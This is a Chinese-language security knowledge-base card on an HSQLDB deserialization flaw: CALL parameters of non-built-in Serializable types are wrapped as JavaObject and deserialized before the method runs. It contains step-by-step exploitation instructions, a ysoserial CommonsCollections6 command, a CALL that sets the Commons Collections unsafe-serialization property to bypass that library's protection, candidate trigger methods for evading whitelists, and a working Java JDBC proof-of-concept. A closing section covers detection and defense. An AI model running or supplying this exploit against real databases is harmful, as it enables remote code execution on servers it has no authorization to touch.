---
id: web-java-component-hsqldb-call-parameter-javaobject-deserialization
title: HSQLDB CALL 参数类型落入 OTHER：非标准 Serializable 参数被包装成 JavaObject，getArguments 触发原生反序列化
type: scenario
domain: web
path: web/java/component
technique: hsqldb-call-parameter-other-javaobject-deserialization
tags:
- java
- hsqldb
- deserialization
- jdbc
- javaobject
- call-statement
- other-type
- ysoserial
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-17'
verification:
  verified_by: verifier-V881
  verified_at: '2026-11-17T00:48:09+08:00'
  notes: 无图条件下按正文核对（42 张 static.zhishibox.net 外链图无 DNS、本地 img 为空）：CALL 引号类名+括号参数格式、参数类型不在内置表且实现 Serializable→OTHER(1111)→JavaObject、Function.getArguments 的 getObject 反序列化、HsqlDateTime/ArrayUtil/WebServer.main/InOutUtil.deserialize 候选、CC6+System.setProperty 关闭 enableUnsafeSerialization 均见正文代码与文字；与既有 HSQLDB 1.8 OBJECT 列卡（同 sink 不同入口）和 CALL 危险静态方法卡边界成立。原文未标 HSQLDB 版本，未设 versions；无图无法核对截图报错/成功复现，PoC 未实跑。
url: /docs/web/java/component/web-java-component-hsqldb-call-parameter-javaobject-deserialization/
draft: false
kb_aliases:
- HSQLDB 参数反序列化
- JavaObject.getObject
- Function.getArguments 反序列化
- CALL 静态方法参数类型 OTHER
- hsqldb call 反序列化
- InOutUtil.deserialize
---

## 一句话结论

HSQLDB 在执行 `CALL "类.公有静态方法"(参数)` 时，如果方法参数的类型不属于 HSQLDB 内置 SQL 类型表、但实现了 `Serializable`，参数会被映射为 `OTHER`（类型码 1111）并包装成 `JavaObject`；`Function.getArguments` 在调用方法前对 `JavaObject` 调用 `getObject()`，最终走 `InOutUtil.deserialize` → `ObjectInputStream.readObject()`，因此在能执行任意 SQL 的场景下，用一条 CALL 语句配合任意可用 gadget（如 CommonsCollections6）即可触发原生反序列化 RCE。

## 原理

- **HSQLDB 的 CALL 解析**：SQL 层允许 `CALL "包.类.方法"(参数)` 反射调用 classpath 上的 public static 方法；参数表达式在 `Function.read()` 中解析，`call "a.b.c"('x')` 这种带引号的类方法名加括号参数的格式才会被识别为可调用的函数。
- **类型映射产生 OTHER**：HSQLDB 为参数选择 `iArgType` 时，会查询内置类型表；若参数类型不在表中且实现了 `Serializable`，该类型被归为 `OTHER`（1111）。`OTHER` 值由 `JavaObject` 承载，内部保存参数的序列化字节。
- **反序列化发生在方法调用之前**：`Function.getArguments(Session)` 遍历参数表达式，`e.getValue(session, iArgType[i])` 取得值后显式判断 `if (o instanceof JavaObject) o = ((JavaObject) o).getObject();`；`JavaObject.getObject()` 调用 `InOutUtil.deserialize(this.data)`，即 `ObjectInputStream.readObject()`。因此即使被调用的静态方法本身完全无害（如 `HsqlDateTime.getTimestampString`），只要其某个参数类型能落入 `OTHER`，序列化数据就会在反射调用前被还原。
- **为什么 payload 能作为参数**：客户端把序列化字节转成十六进制字符串作为 CALL 参数发送；HSQLDB 先按 `OTHER` 类型把该字符串解释为 `JavaObject` 的字节，再在 `getArguments` 中反序列化。整个过程由数据库自身完成，不需要 classpath 上存在 `SerializationUtils`、c3p0 等二次反序列化 sink。
- **协议路径**：客户端经 HSQLDB 的 HTTP/原生协议发送 `Result`（`mode=65547`，即 SQLEXECDIRECT，携带要执行的 SQL 字符串）；服务端 `Result.read` 解析后依次经过 `session.execute`、`dbCommandInterpreter.execute`、`executeImpl` 分发，CALL 语句进入 `executeCallStatement`，最终到 `Function.getArguments`。
- **commons-collections 保护绕过**：较新版本 Commons Collections 在反序列化时检查 `org.apache.commons.collections.enableUnsafeSerialization` 系统属性，默认禁止不安全类；攻击者可先用另一条 CALL 调用 `java.lang.System.setProperty` 把该属性设为 `true`，再发送真正的 gadget payload。

## 触发条件

- 攻击者能对 HSQLDB 执行任意 SQL：SQL 注入到使用 HSQLDB 的应用查询、可控 JDBC URL/连接初始化 SQL（如连接池 `initConnectionSqls`）、或可直接访问的 HSQLDB HTTP/原生服务。
- HSQLDB 运行在目标 JVM 的 classpath 上，且存在可用的原生反序列化 gadget（如 CommonsCollections 系）及其依赖。
- 目标 HSQLDB 版本包含 `JavaObject`/`Function.getArguments` 该行为（文章基于 hsqldb-source-master 分析，未明确标注版本区间）。
- `CALL` 目标方法为 public static，且至少一个参数的类型实现了 `Serializable` 且不在 HSQLDB 内置类型表中。

## 利用步骤

1. 确认可执行 SQL 并识别 HSQLDB 版本/依赖；用简单 `CALL` 试探可调用的 public static 方法。
2. 用 ysoserial 生成 gadget 序列化字节并转十六进制，例如 `CommonsCollections6` 执行命令：
   `java -jar ysoserial-0.0.6-SNAPSHOT-BETA-all.jar CommonsCollections6 "touch /tmp/pwned" > /tmp/calc.ser`。
3. 如使用 CommonsCollections，先关闭不安全序列化保护：
   `call "java.lang.System.setProperty"('org.apache.commons.collections.enableUnsafeSerialization','true')`。
4. 选择参数类型可映射为 `OTHER` 的 public static 方法，把十六进制 payload 作为该参数传入，例如
   `call "org.hsqldb.HsqlDateTime.getTimestampString"('2011-01-01','<hex>');`
   文章还给出 `HsqlDateTime.resetToTime`（Calendar）、`ArrayUtil.haveEqualArrays`/`ArrayCounter.rank`（int[]）、`WebServer.main`（String[]）等候选。
5. 也可直接调用 HSQLDB 自带反序列化入口：`call "org.hsqldb.lib.InOutUtil.deserialize"('<hex>')`（byte[] 参数）。
6. 观察命令执行结果（回显、外带或文件落地），记录 SQL 与 payload 作为证据。

## PoC

```java
import org.apache.commons.codec.binary.Hex;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.sql.*;

public class hsqldbExp {
    public static void main(String[] args) throws Exception {
        String url = "http://localhost:8080";
        String payload = Hex.encodeHexString(Files.readAllBytes(Paths.get("/tmp/calc.ser")));
        String dburl = "jdbc:hsqldb:" + url + "/hsqldb_war_exploded/hsqldb/";
        Class.forName("org.hsqldb.jdbcDriver");
        try (Connection c = DriverManager.getConnection(dburl, "sa", "");
             Statement s = c.createStatement()) {
            // 关闭 CommonsCollections 的不安全序列化保护
            s.execute("call \"java.lang.System.setProperty\"('org.apache.commons.collections.enableUnsafeSerialization','true')");
            // 第二个参数类型为 Calendar（非内置 SQL 类型，映射为 OTHER -> JavaObject）
            s.execute("call \"org.hsqldb.HsqlDateTime.getTimestampString\"('2011-01-01','" + payload + "');");
        }
    }
}
```

```bash
# 生成 CC6 gadget
java -jar ysoserial-0.0.6-SNAPSHOT-BETA-all.jar CommonsCollections6 "touch /tmp/pwned" > /tmp/calc.ser
```

## 变体与关联

- 变体：任何参数类型为 `Calendar`、`int[]`、`String[]`、`byte[]` 等可落入 `OTHER` 的 public static 方法都可作为触发器；直接 `InOutUtil.deserialize` 最直接，但若应用对 `CALL` 目标做白名单，可换用无害方法名绕过。
- 关联：[[web-java-component-hsqldb-javaobject-object-column-deserialization]]（同一 `JavaObject.getObject→InOutUtil.deserialize` sink，入口为 OBJECT 列 `INSERT...SELECT` 的 `Column.convertObject`，环境为 HSQLDB 1.8）；[[web-java-component-hsqldb-call-static-method-rce]]（同为 CALL 入口，但直接调用 JNDI/c3p0/Spring 等危险静态方法，不依赖参数类型包装）。
- 边界：需要可执行 SQL 与可用 gadget；若 Commons Collections 保护无法关闭或存在 JEP 290 全局过滤器，反序列化会被拦截；不同 HSQLDB 版本的类型映射与 `JavaObject` 行为可能不同，文章未给出明确版本区间，需按目标版本验证。

## 检测与防御

- 检测：HSQLDB 日志或应用 SQL 日志中出现 `call "org.hsqldb.`、`InOutUtil.deserialize`、`HsqlDateTime.getTimestampString`、超长十六进制参数、`enableUnsafeSerialization` 系统属性设置等特征。
- 防御：禁止用户输入进入 SQL；对 JDBC URL、驱动类、连接初始化 SQL 做白名单；不向业务暴露 HSQLDB 的 HTTP/原生端口；移除不必要的 HSQLDB 与 CommonsCollections 依赖。
- 加固：启用 JEP 290 序列化过滤器（`jdk.serialFilter`）或全套反序列化白名单；升级 HSQLDB 并复核 `CALL`/`CREATE FUNCTION` 行为；对数据库进程异常子进程/文件写入做监控。
